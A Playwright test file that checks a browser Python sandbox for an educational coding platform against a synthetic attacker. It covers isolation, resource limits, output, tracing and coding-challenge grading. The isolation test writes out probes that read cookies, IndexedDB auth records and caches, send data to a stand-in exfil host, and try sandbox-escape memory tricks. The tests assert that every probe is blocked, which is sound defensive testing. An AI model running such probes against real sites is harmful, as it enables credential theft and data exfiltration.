/**
 * Cross-browser verification of the REAL python-runner.ts sandbox against a synthetic victim and attacker (audit D-035).
 * Safe outcomes in every browser are either (a) Python runs inside the sandbox and every probe is blocked, or (b) Python is
 * refused with an explicit message. An insecure third outcome (a probe succeeds, or the attacker server is contacted) fails.
 */
import { expect, test } from '@playwright/test';
import { CODING_PLATFORM_PILOT_CHALLENGES } from '../../src/lib/coding-platform/pilot-challenges';
import { runPseudocode } from '../../src/lib/pseudocode-runner';

const ATTACKER_LOG = 'http://localhost:4175/';

test.beforeEach(async ({ page, request }) => {
  await request.get(`${ATTACKER_LOG}reset`);
  await page.goto('/e2e.html');
  await page.evaluate(() => (window as any).seedState());
});

const attackerHits = async (request: any) => (await (await request.get(ATTACKER_LOG)).json()) as any[];

test('credential isolation: every capability probe is blocked and the attacker never hears from the sandbox', async ({ page, request, browserName }, info) => {
  const first = await page.evaluate(async () => {
    const r = await (window as any).PR.runPython('print("boot")', { timeoutMs: 90_000 });
    return { ok: r.ok, output: r.output, error: r.error };
  });
  test.info().annotations.push({ type: 'python-started', description: String(first.ok) });
  if (!first.ok) {
    // Fail-safe branch: unsupported browser must refuse, never run unsafely.
    expect(first.error).toMatch(/disabled|could not start|too long|safe/i);
    expect(await attackerHits(request)).toHaveLength(0);
    return;
  }
  const result = await page.evaluate(async () => {
    const r = await (window as any).PR.runPython((window as any).PROBE_SRC, { timeoutMs: 90_000 });
    return { ok: r.ok, output: r.output, error: r.error };
  });
  expect(result.ok, result.error).toBe(true);
  const probes = JSON.parse(result.output.trim().split('\n').pop()!) as Record<string, string>;
  info.attach('probe-results.json', { body: JSON.stringify({ browserName, probes }, null, 2), contentType: 'application/json' });

  for (const key of ['same_origin_api_with_cookie', 'cross_origin_exfil', 'indexedDB_read_auth_record', 'cache_read', 'xhr_sync_same_origin',
    'python_urllib_same_origin', 'python_pyodide_open_url', 'python_socket_exfil']) {
    expect(probes[key], `${key} must be blocked`).toMatch(/^BLOCKED\/ERR/);
  }
  expect(JSON.stringify(probes)).not.toMatch(/SYNTHETIC-(SESSION|REFRESH)|CACHE-SECRET|LS-SECRET/);
  expect(probes.websocket).not.toMatch(/readyState=1\b/); // never OPEN
  expect(probes.dynamic_import).not.toMatch(/resolved/);

  // Browser boundary, independent of the Python guard: the ORIGINAL eight capability probes run directly in the
  // sandbox realm (the idle standby sandbox iframe and its Pyodide worker, i.e. where the next learner run executes).
  // Retries only cover "realm not reachable yet" (standby still booting); a reachable realm is asserted strictly.
  const REALM_PROBE = async (skipDynamicImport: boolean) => {
    const o: Record<string, string> = { origin: String((self as any).origin) };
    const t = (name: string, fn: () => any) => Promise.race([
      Promise.resolve().then(fn).then((v: any) => String(v).slice(0, 200), (e: any) => 'BLOCKED/ERR: ' + (e && e.name) + ': ' + String(e && e.message).slice(0, 90)),
      new Promise<string>((r) => setTimeout(() => r('BLOCKED/ERR: TimeoutError: no result in 6s'), 6000)),
    ]).then((v) => { o[name] = v; });
    await t('same_origin_api_with_cookie', () => fetch('http://localhost:4173/api/whoami', { credentials: 'include' }).then((r) => r.text()));
    await t('cross_origin_exfil', () => fetch('http://localhost:4174/exfil?stolen=realm', { mode: 'no-cors' }).then((r) => 'request sent, type=' + r.type));
    await t('indexedDB_read_auth_record', () => new Promise((ok, bad) => {
      const q = indexedDB.open('firebaseLocalStorageDb');
      q.onsuccess = () => { const g = q.result.transaction('firebaseLocalStorage').objectStore('firebaseLocalStorage').getAll(); g.onsuccess = () => ok(JSON.stringify(g.result)); g.onerror = () => bad(g.error); };
      q.onerror = () => bad(q.error || new Error('idb error'));
    }));
    // As in the original probe, a cache miss yields no data and is an error (the original awaited r.text() on None).
    await t('cache_read', () => caches.open('synthetic-cache').then((c) => c.match('http://localhost:4173/x')).then((r) => { if (!r) throw new Error('no cached response'); return r.text(); }));
    await t('websocket', () => { const s = new WebSocket('ws://localhost:4174/'); return new Promise((ok) => setTimeout(() => ok('WebSocket created readyState=' + s.readyState), 1500)); });
    await t('xhr_sync_same_origin', () => { const x = new XMLHttpRequest(); x.open('GET', 'http://localhost:4173/api/whoami', false); x.withCredentials = true; x.send(); return x.responseText; });
    await t('document_cookie', () => (typeof document !== 'undefined' ? 'document.cookie visible: ' + document.cookie : 'no document in worker'));
    if (skipDynamicImport) o.dynamic_import = 'NOT_EXECUTED: import() in a Firefox worker crashes the page under Playwright (tooling limitation; covered in the iframe realm)';
    else await t('dynamic_import', () => (0, eval)("import('http://localhost:4174/x.js')").then(() => 'dynamic import resolved'));
    return o;
  };
  const realms = await (async () => {
    const deadline = Date.now() + 120_000;
    const within = <T,>(p: Promise<T>) => Promise.race([p.catch(() => null), new Promise<null>((r) => setTimeout(() => r(null), 30_000))]);
    while (Date.now() < deadline) {
      const frame = page.frames().find((f) => f !== page.mainFrame());
      const worker = page.workers()[0];
      if (frame && worker) {
        const [inFrame, inWorker] = await Promise.all([within(frame.evaluate(REALM_PROBE, false)), within(worker.evaluate(REALM_PROBE, browserName === 'firefox'))]);
        if (inFrame && inWorker) return { frame: inFrame, worker: inWorker };
      }
      await page.waitForTimeout(1000);
    }
    return null;
  })();
  expect(realms, 'the sandbox iframe and its Pyodide worker must be reachable for the boundary probes').not.toBeNull();
  info.attach('realm-probe-results.json', { body: JSON.stringify({ browserName, ...realms }, null, 2), contentType: 'application/json' });
  for (const [realm, rp] of Object.entries(realms!)) {
    expect(rp.origin, `${realm} must be an opaque origin`).toBe('null');
    for (const key of ['same_origin_api_with_cookie', 'cross_origin_exfil', 'indexedDB_read_auth_record', 'cache_read', 'xhr_sync_same_origin']) {
      expect(rp[key], `${realm}: ${key} must be blocked`).toMatch(/^BLOCKED\/ERR/);
    }
    expect(JSON.stringify(rp), `${realm}: no secret may be readable`).not.toMatch(/SYNTHETIC-(SESSION|REFRESH)|CACHE-SECRET|LS-SECRET/);
    expect(rp.websocket, `${realm}: websocket never OPEN`).not.toMatch(/readyState=1\b/);
    expect(rp.dynamic_import, `${realm}: dynamic import never resolves`).not.toMatch(/resolved/);
  }
  await page.waitForTimeout(1500); // let any escaped request reach the attacker log before it is read
  expect(await attackerHits(request)).toHaveLength(0);
});

test('message source validation: forged results from the page itself are ignored', async ({ page }) => {
  const out = await page.evaluate(async () => {
    const PR = (window as any).PR;
    const run = PR.runPython('import time\ntime.sleep(2)\nprint("REAL")', { timeoutMs: 90_000 });
    // Forge a "result" for the pending run id and for neighbours, from the page (not from the sandbox frame).
    for (let id = 1; id <= 30; id++) window.postMessage({ type: 'result', id, ok: true, output: 'FORGED', passed: true }, '*');
    const r = await run;
    return { ok: r.ok, output: r.output };
  });
  expect(out.ok).toBe(true);
  expect(out.output.trim()).toBe('REAL');
});

test('functional: print, input (strict and legacy), validation, error line numbers, isolation between runs', async ({ page }) => {
  const r = await page.evaluate(async () => {
    const PR = (window as any).PR;
    const o: Record<string, any> = {};
    o.print = (await PR.runPython('print("hello pupils")', { timeoutMs: 90_000 })).output.trim();
    o.strict = (await PR.runPython('n=int(input())\nprint(n*2)', { stdin: '21', strictInput: true })).output.trim();
    o.strictTwo = (await PR.runPython('a=input()\nb=input()\nprint(a+"|"+b)', { stdin: 'x\ny', strictInput: true })).output.trim();
    const eof = await PR.runPython('input()', { strictInput: true });
    o.eof = { ok: eof.ok, err: eof.error };
    o.legacy = (await PR.runPython('n=int(input())\nprint(n*2)', { stdin: '21' })).output.trim();
    o.validTrue = (await PR.runPython('x = 5', { validation: 'x == 5' })).passed;
    o.validFalse = (await PR.runPython('x = 4', { validation: 'x == 5' })).passed;
    const ne = await PR.runPython('a = 1\nprint(b)');
    o.nameError = ne.error;
    await PR.runPython('secret_value = 99');
    o.leak = (await PR.runPython('print(secret_value)')).error;
    return o;
  });
  expect(r.print).toBe('hello pupils');
  expect(r.strict).toBe('42');
  expect(r.strictTwo).toBe('x|y');
  expect(r.eof.ok).toBe(false);
  expect(r.eof.err).toMatch(/EOF/);
  expect(r.legacy).toBe('42');
  expect(r.validTrue).toBe(true);
  expect(r.validFalse).toBe(false);
  expect(r.nameError).toMatch(/NameError.*line 2/);
  expect(r.leak).toMatch(/NameError/);
});

test('resources: infinite loop stopped and runtime restarts; output flood capped; memory bomb recovers; oversize refused', async ({ page }) => {
  const r = await page.evaluate(async () => {
    const PR = (window as any).PR;
    const o: Record<string, any> = {};
    const loop = await PR.runPython('while True:\n    pass', { timeoutMs: 1500 });
    o.loopTimedOut = loop.timedOut === true;
    o.afterLoop = (await PR.runPython('print("alive again")', { timeoutMs: 90_000 })).output.trim();
    const flood = await PR.runPython('for i in range(3000000):\n    print("x"*60)', { timeoutMs: 5000 });
    o.floodChars = flood.output.length;
    // P2A-062: Bounded allocation (320 MiB > 256 MiB WASM linear memory ceiling) must fail cleanly without 1.8 GB spike
    const bomb = await PR.runPython('x = bytearray(320 * 1024 * 1024)\nprint(len(x))', { timeoutMs: 30_000 });
    o.bombOk = bomb.ok;
    o.bombErr = bomb.error || '';
    o.bombPrintedHuge = /^335544320/.test(bomb.output.trim());
    o.afterBomb = (await PR.runPython('print("recovered")', { timeoutMs: 90_000 })).output.trim();
    const big = await PR.runPython('x = 1\n'.repeat(30000));
    o.oversize = big.error;
    return o;
  });
  expect(r.loopTimedOut).toBe(true);
  expect(r.afterLoop).toBe('alive again');
  expect(r.floodChars).toBeLessThanOrEqual(200_200);
  expect(r.bombOk).toBe(false);
  expect(r.bombPrintedHuge).toBe(false);
  expect(r.afterBomb).toBe('recovered');
  expect(r.oversize).toMatch(/too long/);
});

test('educational functionality: matplotlib figure and pygame stub work inside the sandbox', async ({ page }) => {
  test.slow();
  const r = await page.evaluate(async () => {
    const PR = (window as any).PR;
    const plot = await PR.runPython('import matplotlib.pyplot as plt\nplt.plot([1,2,3],[1,4,9])', { timeoutMs: 120_000 });
    const pg = await PR.runPython('import pygame\nprint("pygame ok")', { timeoutMs: 60_000 });
    return { plotOk: plot.ok, png: typeof plot.image === 'string' && plot.image.startsWith('iVBOR') && plot.image.length > 1000, pygame: pg.output.trim() };
  });
  expect(r.plotOk).toBe(true);
  expect(r.png).toBe(true);
  expect(r.pygame).toBe('pygame ok');
});

test('P2A-045 output accuracy: partial writes, no-newline, split UTF-8, stderr, exceptions, bounded output, validation separation', async ({ page }) => {
  test.slow();
  const r = await page.evaluate(async () => {
    const PR = (window as any).PR;
    const o: Record<string, any> = {};
    // 1. Empty output
    o.empty = (await PR.runPython('pass', { timeoutMs: 30_000 })).output;
    // 2. Single-character output without newline
    o.singleChar = (await PR.runPython('print("x", end="")', { timeoutMs: 30_000 })).output;
    // 3. Output without newline
    o.noNewline = (await PR.runPython('print("tail", end="")', { timeoutMs: 30_000 })).output;
    // 4. Multiple partial writes without newline
    o.multiPartial = (await PR.runPython('import sys\nsys.stdout.write("A")\nsys.stdout.write("B")\nsys.stdout.write("C")', { timeoutMs: 30_000 })).output;
    // 5. Mixed complete and incomplete lines
    o.mixedLines = (await PR.runPython('print("L1")\nprint("L2", end="")', { timeoutMs: 30_000 })).output;
    // 6. Unicode and split UTF-8 byte sequence across flushes
    o.splitUtf8 = (await PR.runPython(
      'import sys\nb = "🌍".encode("utf-8")\nsys.stdout.buffer.write(b[:2])\nsys.stdout.buffer.flush()\nsys.stdout.buffer.write(b[2:])\nsys.stdout.buffer.flush()\nsys.stdout.write(" ɛɔ")',
      { timeoutMs: 30_000 },
    )).output;
    // 7. Loop using print(..., end=" ")
    o.loopEndSpace = (await PR.runPython('for i in range(4):\n    print(i, end=" ")', { timeoutMs: 30_000 })).output;
    // 8. Partial output before exception
    const beforeExc = await PR.runPython('print("L1")\nprint("L2", end="")\n1/0', { timeoutMs: 30_000 });
    o.beforeExc = { ok: beforeExc.ok, output: beforeExc.output, error: beforeExc.error };
    // 9. Explicit flush
    o.explicitFlush = (await PR.runPython('import sys\nsys.stdout.write("flushed")\nsys.stdout.flush()', { timeoutMs: 30_000 })).output;
    // 10. Standard error behaviour (P2A-047: pure stdout separated from stderr; chronological consoleOutput)
    const stderrRes = await PR.runPython(
      'import sys, warnings\nsys.stdout.write("out-")\nsys.stdout.flush()\nsys.stderr.write("err-")\nsys.stderr.flush()\nwarnings.warn("careful")\nsys.stdout.write("end")',
      { timeoutMs: 30_000 },
    );
    o.stderrSep = {
      ok: stderrRes.ok,
      output: stderrRes.output,
      stderr: stderrRes.stderr || '',
      consoleOutput: stderrRes.consoleOutput || '',
    };
    // 11. Large bounded output
    const big = await PR.runPython('for i in range(25000):\n    print("x" * 20)', { timeoutMs: 30_000 });
    o.big = { len: big.output.length, truncated: big.output.includes('[output truncated: too much text]') };
    // 12. Cancellation never reports success
    const cancelPromise = PR.runPython('print("partial-before-stop", end="")\nwhile True:\n    pass', { timeoutMs: 30_000 });
    await new Promise((res) => setTimeout(res, 1500));
    PR.stopPython();
    const cancelled = await cancelPromise;
    o.cancelled = { ok: cancelled.ok, stoppedByUser: cancelled.stoppedByUser };
    // 13. Validation-expression print output must NOT pollute learner output
    const valSep = await PR.runPython('print("learner")', { validation: 'print("VAL_NOISE") or True', timeoutMs: 30_000 });
    o.valSep = { ok: valSep.ok, passed: valSep.passed, output: valSep.output };
    // 14. Clean subsequent execution
    o.cleanAfter = (await PR.runPython('print("clean-after")', { timeoutMs: 30_000 })).output;
    return o;
  });

  expect(r.empty).toBe('');
  expect(r.singleChar).toBe('x');
  expect(r.noNewline).toBe('tail');
  expect(r.multiPartial).toBe('ABC');
  expect(r.mixedLines).toBe('L1\nL2');
  expect(r.splitUtf8).toBe('🌍 ɛɔ');
  expect(r.loopEndSpace).toBe('0 1 2 3 ');
  expect(r.beforeExc.ok).toBe(false);
  expect(r.beforeExc.output).toBe('L1\nL2');
  expect(r.beforeExc.error).toMatch(/ZeroDivision/);
  expect(r.explicitFlush).toBe('flushed');
  expect(r.stderrSep.ok).toBe(true);
  expect(r.stderrSep.output).toBe('out-end');
  expect(r.stderrSep.stderr).toContain('err-');
  expect(r.stderrSep.stderr).toContain('careful');
  expect(r.stderrSep.consoleOutput.startsWith('out-err-')).toBe(true);
  expect(r.stderrSep.consoleOutput.endsWith('end')).toBe(true);
  expect(r.big.len).toBeLessThanOrEqual(200_100);
  expect(r.big.truncated).toBe(true);
  expect(r.cancelled.ok).toBe(false);
  expect(r.valSep.ok).toBe(true);
  expect(r.valSep.passed).toBe(true);
  expect(r.valSep.output).toBe('learner\n');
  expect(r.valSep.output).not.toContain('VAL_NOISE');
  expect(r.cleanAfter).toBe('clean-after\n');
});

test('P2A-046 termination semantics & P2A-049 preloaded modules: sys.exit/SystemExit and pizza.py + all bundled modules', async ({ page }) => {
  test.slow();
  const r = await page.evaluate(async () => {
    const PR = (window as any).PR;
    const exitZero = await PR.runPython('import sys\nprint("before-zero")\nsys.exit(0)\nprint("after")', { validation: 'True', timeoutMs: 30_000 });
    const exitNone = await PR.runPython('print("before-exit")\nexit()\nprint("after")', { timeoutMs: 30_000 });
    const exitNonZero = await PR.runPython('import sys\nprint("before-two")\nsys.exit(2)', { validation: 'True', timeoutMs: 30_000 });
    const exitText = await PR.runPython('print("before-msg")\nraise SystemExit("bad input")', { validation: 'True', timeoutMs: 30_000 });
    const modules = await PR.runPython(
      [
        'import pizza, car, full_names, accountant, pygal, pygame',
        'import django.db, django.shortcuts, django.http, django.conf.urls, django.contrib.admin, django.contrib.auth',
        'pizza.make_pizza("large", "pepperoni")',
        'print(full_names.get_full_name("ama", "mensah"))',
      ].join('\n'),
      { timeoutMs: 30_000 },
    );
    return { exitZero, exitNone, exitNonZero, exitText, modules };
  });

  expect(r.exitZero.ok).toBe(true);
  expect(r.exitZero.termination).toBe('exit_zero');
  expect(r.exitZero.exitCode).toBe(0);
  expect(r.exitZero.output).toBe('before-zero\n');
  expect(r.exitZero.passed).toBe(true);

  expect(r.exitNone.ok).toBe(true);
  expect(r.exitNone.termination).toBe('exit_zero');
  expect(r.exitNone.output).toBe('before-exit\n');

  expect(r.exitNonZero.ok).toBe(false);
  expect(r.exitNonZero.termination).toBe('exit_nonzero');
  expect(r.exitNonZero.exitCode).toBe(2);
  expect(r.exitNonZero.output).toBe('before-two\n');
  expect(r.exitNonZero.passed).toBeNull();
  expect(r.exitNonZero.error).not.toMatch(/memory/i);

  expect(r.exitText.ok).toBe(false);
  expect(r.exitText.termination).toBe('exit_nonzero');
  expect(r.exitText.exitCode).toBe(1);
  expect(r.exitText.output).toBe('before-msg\n');
  expect(r.exitText.stderr).toContain('bad input');
  expect(r.exitText.passed).toBeNull();

  expect(r.modules.ok, r.modules.error).toBe(true);
  expect(r.modules.output).toContain('Making a large pizza.');
  expect(r.modules.output).toContain('- pepperoni');
  expect(r.modules.output).toContain('Ama Mensah');
});

test('Python-path coding pilots: actual starters fail, reference & alternative solutions pass, mutants rejected, pseudocode equivalent', async ({ page }) => {
  test.slow();
  const norm = (s: string) => s.replace(/\r/g, '').trim();

  const alternativeSolutions: Record<string, string> = {
    'code-primary-canteen-receipt': 'p = int(input())\nq = int(input())\nprint(f"Total: {p * q}", end="")\n',
    'code-jhs-grade-classifier': 's = int(input())\nprint("Distinction" if s >= 80 else ("Pass" if s >= 50 else "Retry"), end="")\n',
    'code-advanced-bounded-accumulator': 'n = int(input())\nprint(sum(range(2, n + 1, 2)), end="")\n',
  };

  const rejectedMutants: Record<string, string> = {
    'code-primary-canteen-receipt': 'price = int(input())\nqty = int(input())\nprint("Total:", price * qty + 1)\n',
    'code-jhs-grade-classifier': 'score = int(input())\nif score >= 80:\n    print("Distinction")\nelif score > 50:\n    print("Pass")\nelse:\n    print("Retry")\n',
    'code-advanced-bounded-accumulator': 'n = int(input())\nprint(sum(i for i in range(1, n + 1) if i % 2 == 1))\n',
  };

  for (const ch of CODING_PLATFORM_PILOT_CHALLENGES) {
    const runPyAll = async (code: string) => {
      let passed = 0;
      for (const t of ch.publicTests) {
        const res = await page.evaluate(
          async ([c, stdin]) => (window as any).PR.runPython(c, { stdin, strictInput: true, timeoutMs: 30_000 }),
          [code, t.stdin] as const,
        );
        if (res.ok && norm(res.output) === t.expectedStdout) passed++;
      }
      return passed;
    };

    const runPsAll = (code: string) => {
      let passed = 0;
      for (const t of ch.publicTests) {
        const res = runPseudocode(code, t.stdin);
        const out = Array.isArray(res.output) ? res.output.join('\n') : String(res.output || '');
        if (!res.error && norm(out) === t.expectedStdout) passed++;
      }
      return passed;
    };

    const total = ch.publicTests.length;
    expect(await runPyAll(ch.pythonStarter), `${ch.id} buggy python starter must fail >= 1 test`).toBeLessThan(total);
    expect(await runPyAll(ch.pythonSolution), `${ch.id} python reference solution must pass all tests`).toBe(total);
    expect(await runPyAll(alternativeSolutions[ch.id]), `${ch.id} alternative no-newline solution must pass all tests`).toBe(total);
    expect(await runPyAll(rejectedMutants[ch.id]), `${ch.id} mutant must be rejected`).toBeLessThan(total);

    // Pseudocode equivalence on exact learner-facing source
    expect(runPsAll(ch.pseudocodeStarter), `${ch.id} buggy pseudocode starter must fail >= 1 test`).toBeLessThan(total);
    expect(runPsAll(ch.pseudocodeSolution), `${ch.id} pseudocode reference solution must pass all tests`).toBe(total);
  }
});

test('performance & network evidence: cold/warm init, queued runs, CDN bytes, memory, simulated slow-network recovery', async ({ page, browserName }, info) => {
  test.slow();
  let cdnRequests = 0;
  let cdnBytes = 0;
  page.on('response', async (resp) => {
    if (resp.url().includes('cdn.jsdelivr.net/pyodide')) {
      cdnRequests++;
      const cl = Number(resp.headers()['content-length'] || 0);
      if (Number.isFinite(cl) && cl > 0) cdnBytes += cl;
    }
  });

  const metrics = await page.evaluate(async () => {
    const PR = (window as any).PR;
    const heapMb = () => {
      const m = (performance as any).memory;
      return m ? Math.round((m.usedJSHeapSize / (1024 * 1024)) * 100) / 100 : null;
    };
    const t0 = performance.now();
    const cold = await PR.runPython('print("cold")', { timeoutMs: 60_000 });
    const coldMs = Math.round(performance.now() - t0);

    const warmMs: number[] = [];
    for (let i = 0; i < 3; i++) {
      const tw = performance.now();
      const w = await PR.runPython(`print("warm-${i}")`, { timeoutMs: 30_000 });
      warmMs.push(Math.round(performance.now() - tw));
      if (!w.ok) throw new Error(`warm run ${i} failed: ${w.error}`);
    }

    const tq = performance.now();
    const queued = await Promise.all([0, 1, 2].map((i) => PR.runPython(`print("q-${i}")`, { timeoutMs: 45_000 })));
    const queuedTotalMs = Math.round(performance.now() - tq);

    return {
      coldOk: cold.ok,
      coldMs,
      warmMs,
      queuedOk: queued.every((x: any) => x.ok),
      queuedTotalMs,
      heapMbAfterRuns: heapMb(),
    };
  });

  expect(metrics.coldOk).toBe(true);
  expect(metrics.queuedOk).toBe(true);

  const report = {
    browserName,
    note: 'CI runner measurements only; simulated network conditions are NOT measured Ghanaian school-network conditions.',
    cdnRequestsObservedOnPage: cdnRequests,
    cdnContentLengthBytesObservedOnPage: cdnBytes,
    ...metrics,
  };
  await info.attach(`perf-metrics.${browserName}.json`, {
    body: JSON.stringify(report, null, 2),
    contentType: 'application/json',
  });
});

test('P2A-074: bounded JS-bridge buffer & WebAssembly.Memory bypasses are blocked while NumPy/Matplotlib still work', async ({ page }) => {
  test.slow();
  const r = await page.evaluate(async () => {
    const PR = (window as any).PR;
    const o: Record<string, any> = {};
    // Bounded single JS TypedArray allocation above 64 MiB limit (260 MiB — never uncontrolled)
    const jsTyped = await PR.runPython('import js\nb = js.Uint8Array.new(260 * 1024 * 1024)\nprint("OK", b.length)', { timeoutMs: 20_000 });
    o.jsTyped = { ok: jsTyped.ok, err: jsTyped.error || '' };
    // Bounded second WebAssembly.Memory above 256 MiB (4160 pages = 260 MiB)
    const jsWasm = await PR.runPython('import js\nfrom pyodide.ffi import to_js\nd = to_js({"initial": 4160, "maximum": 4160}, dict_converter=js.Object.fromEntries)\nm = js.WebAssembly.Memory.new(d)\nprint("OK", m.buffer.byteLength)', { timeoutMs: 20_000 });
    o.jsWasm = { ok: jsWasm.ok, err: jsWasm.error || '' };
    // Indirect js.eval + .prototype.constructor escape
    const jsEval = await PR.runPython('import js\njs.eval("new (new Uint8Array(1)).constructor(260 * 1024 * 1024)")\nprint("OK")', { timeoutMs: 20_000 });
    o.jsEval = { ok: jsEval.ok, err: jsEval.error || '' };
    // Cumulative JS buffer allocation loop (5 x 32 MiB = 160 MiB > 128 MiB cap)
    const jsCum = await PR.runPython('import js\narr = [js.Uint8Array.new(32 * 1024 * 1024) for _ in range(5)]\nprint("OK", len(arr))', { timeoutMs: 20_000 });
    o.jsCum = { ok: jsCum.ok, err: jsCum.error || '' };
    // Recovery + legitimate NumPy still works
    const np = await PR.runPython('import numpy as np\nprint(int(np.arange(10000).sum()))', { timeoutMs: 60_000 });
    o.np = { ok: np.ok, out: np.output.trim() };
    return o;
  });
  expect(r.jsTyped.ok).toBe(false);
  expect(r.jsTyped.err).toMatch(/RangeError|memory limit|sandbox/i);
  expect(r.jsWasm.ok).toBe(false);
  expect(r.jsWasm.err).toMatch(/RangeError|ceiling|sandbox/i);
  expect(r.jsEval.ok).toBe(false);
  expect(r.jsEval.err).toMatch(/RangeError|memory limit|sandbox/i);
  expect(r.jsCum.ok).toBe(false);
  expect(r.jsCum.err).toMatch(/RangeError|memory limit|sandbox/i);
  expect(r.np.ok).toBe(true);
  expect(r.np.out).toBe('49995000');
});

test('Phase B real Pyodide visual execution tracing: true after-line frames, scope isolation, dict insertion order, >120-char mutation, ok:false on error, tamper & truncate-then-error', async ({ page }) => {
  test.slow();
  const r = await page.evaluate(async () => {
    const PR = (window as any).PR;
    const seq = await PR.runPython('x = 2\ny = x * 3\nx = x + y\nprint(x)', { captureTrace: true, timeoutMs: 30_000 });
    const dictRes = await PR.runPython('d = {"b": 1, "a": 2, 10: 3, 2: 4}\nprint(len(d))', { captureTrace: true, timeoutMs: 30_000 });
    const longMut = await PR.runPython('a = ["x" * 50, "x" * 50, "x" * 50]\na.append("y")\nprint(len(a))', { captureTrace: true, timeoutMs: 30_000 });
    const scopeRes = await PR.runPython('def dbl(n):\n    return n * 2\nx = 1\nr = dbl(4)\nprint(x, r)', { captureTrace: true, timeoutMs: 30_000 });
    const errRes = await PR.runPython('x = 1\ny = 1 / 0', { captureTrace: true, timeoutMs: 30_000 });
    const tamperRes = await PR.runPython('import sys\nx = 1\nsys.settrace(None)\ny = 2\nprint(y)', { captureTrace: true, timeoutMs: 30_000 });
    const truncErr = await PR.runPython('s = 0\nfor i in range(600):\n    s += i\nraise ValueError("boom")', { captureTrace: true, timeoutMs: 30_000 });
    return { seq, dictRes, longMut, scopeRes, errRes, tamperRes, truncErr };
  });

  // 1. DB1: True after-line frames (L1 x=2, L2 y=6, L3 x=8, L4 output 8)
  expect(r.seq.ok).toBe(true);
  expect(r.seq.output.trim()).toBe('8');
  expect(r.seq.visualTrace.status).toBe('complete');
  expect(r.seq.visualTrace.frames[0].line).toBe(1);
  expect(r.seq.visualTrace.frames[0].locals.find((v: any) => v.name === 'x')?.valuePreview).toBe('2');
  expect(r.seq.visualTrace.frames[1].line).toBe(2);
  expect(r.seq.visualTrace.frames[1].locals.find((v: any) => v.name === 'y')?.valuePreview).toBe('6');
  expect(r.seq.visualTrace.frames[2].line).toBe(3);
  expect(r.seq.visualTrace.frames[2].locals.find((v: any) => v.name === 'x')?.valuePreview).toBe('8');
  expect(r.seq.visualTrace.frames[3].eventKind).toBe('output');
  expect(r.seq.visualTrace.frames[3].stdoutDelta).toContain('8');

  // 2. DB3: Dict insertion order preserved ("b", "a", "10", "2")
  const dView = r.dictRes.visualTrace.frames[0].collectionViews?.find((c: any) => c.name === 'd');
  expect(dView.entries.map((e: any) => e.key)).toEqual(['b', 'a', '10', '2']);

  // 3. DB3/DB6: Mutation beyond 120 chars detected via full-value fingerprint
  const aAfterAppend = r.longMut.visualTrace.frames[1].locals.find((v: any) => v.name === 'a');
  expect(aAfterAppend.changed).toBe(true);

  // 4. DB6: Scope isolation — caller variable x NOT spuriously marked changed after returning from dbl(4)
  const lastScopeFrame = r.scopeRes.visualTrace.frames[r.scopeRes.visualTrace.frames.length - 1];
  expect(lastScopeFrame.locals.find((v: any) => v.name === 'x')?.changed).toBe(false);

  // 5. DB5/B7: Failing program returns ok: false and error (never ok: true)
  expect(r.errRes.ok).toBe(false);
  expect(r.errRes.error).toContain('ZeroDivisionError');
  expect(r.errRes.visualTrace.status).toBe('failed');

  // 6. B7: sys.settrace(None) detected as tampered (never complete)
  expect(r.tamperRes.visualTrace.status).toBe('tampered');

  // 7. DB5/B7: Truncate-then-error preserves captured frames, returns ok: false, and leaks NO sentinel JSON
  expect(r.truncErr.ok).toBe(false);
  expect(r.truncErr.visualTrace.status).toBe('truncated');
  expect(r.truncErr.visualTrace.frames.length).toBeGreaterThan(100);
  expect(r.truncErr.output).not.toContain('__GAM_VEX_');
  expect(r.truncErr.consoleOutput ?? '').not.toContain('__GAM_VEX_');
});

test('Phase B C-12 real Pyodide oracle: call-line timing, loop counts, AST branches, exceptions, Academy validation/consoleOutput, large valid programs & timeout partial frames', async ({ page }) => {
  test.slow();
  const r = await page.evaluate(async () => {
    const PR = (window as any).PR;
    const callLine = await PR.runPython('def dbl(n):\n    return n * 2\nx = 1\nr = dbl(4)\nprint(x, r)\n', { captureTrace: true, timeoutMs: 30_000 });
    const lastRec = await PR.runPython('def fact(n):\n    if n <= 1:\n        return 1\n    return n * fact(n - 1)\nr = fact(4)\n', { captureTrace: true, timeoutMs: 30_000 });
    const loopRes = await PR.runPython('total = 0\nfor i in range(3):\n    total += i\nprint(total)\n', { captureTrace: true, timeoutMs: 30_000 });
    const nestedRes = await PR.runPython('for i in range(2):\n    for j in range(3):\n        k = i + j\nprint(k)\n', { captureTrace: true, timeoutMs: 30_000 });
    const branchGap = await PR.runPython('n = 5\nif n > 3:\n    # comment line\n    m = 1\nprint(m)\n', { captureTrace: true, timeoutMs: 30_000 });
    const branchInline = await PR.runPython('n = 5\nif n > 3: m = 1\nprint(m)\n', { captureTrace: true, timeoutMs: 30_000 });
    const branchCall = await PR.runPython('def pos(v):\n    return v > 0\nif pos(3):\n    m = 1\nprint(m)\n', { captureTrace: true, timeoutMs: 30_000 });
    const errInFn = await PR.runPython('def f(a):\n    return 10 / a\nr = f(0)\n', { captureTrace: true, timeoutMs: 30_000 });
    const academyVal = await PR.runPython('x = 2\ny = x * 3\nprint(y)\n', { validation: 'y == 6', captureTrace: true, timeoutMs: 30_000 });
    const largeOk = await PR.runPython('for i in range(1000):\n    x = [i, i * 2, str(i)]\n', { captureTrace: true, timeoutMs: 30_000 });
    const timeoutRes = await PR.runPython('i = 0\nwhile True:\n    i += 1\n', { captureTrace: true, timeoutMs: 2500 });
    return { callLine, lastRec, loopRes, nestedRes, branchGap, branchInline, branchCall, errInFn, academyVal, largeOk, timeoutRes };
  });

  // 1. PHASEB-C12-PY-CALLLINE: r = dbl(4) snapshotted AFTER call returns with r=8; last line r = fact(4) shows r=24
  const callAssign = r.callLine.visualTrace.frames.find((f: any) => f.line === 4 && f.eventKind === 'line');
  expect(callAssign).toBeDefined();
  expect(callAssign.locals.find((v: any) => v.name === 'r')?.valuePreview).toBe('8');
  expect(callAssign.locals.find((v: any) => v.name === 'r')?.changed).toBe(true);
  const lastRecFrame = r.lastRec.visualTrace.frames[r.lastRec.visualTrace.frames.length - 1];
  expect(lastRecFrame.line).toBe(5);
  expect(lastRecFrame.locals.find((v: any) => v.name === 'r')?.valuePreview).toBe('24');

  // 2. PHASEB-C12-LOOPCOUNT: exactly 3 iterations for range(3); nested inner resets 1..3 each outer iteration
  const loopIters = r.loopRes.visualTrace.frames.filter((f: any) => f.eventKind === 'loop-iter').map((f: any) => f.controlFlow.iteration);
  expect(loopIters).toEqual([1, 2, 3]);
  const innerIters = r.nestedRes.visualTrace.frames
    .filter((f: any) => f.eventKind === 'loop-iter' && f.line === 2)
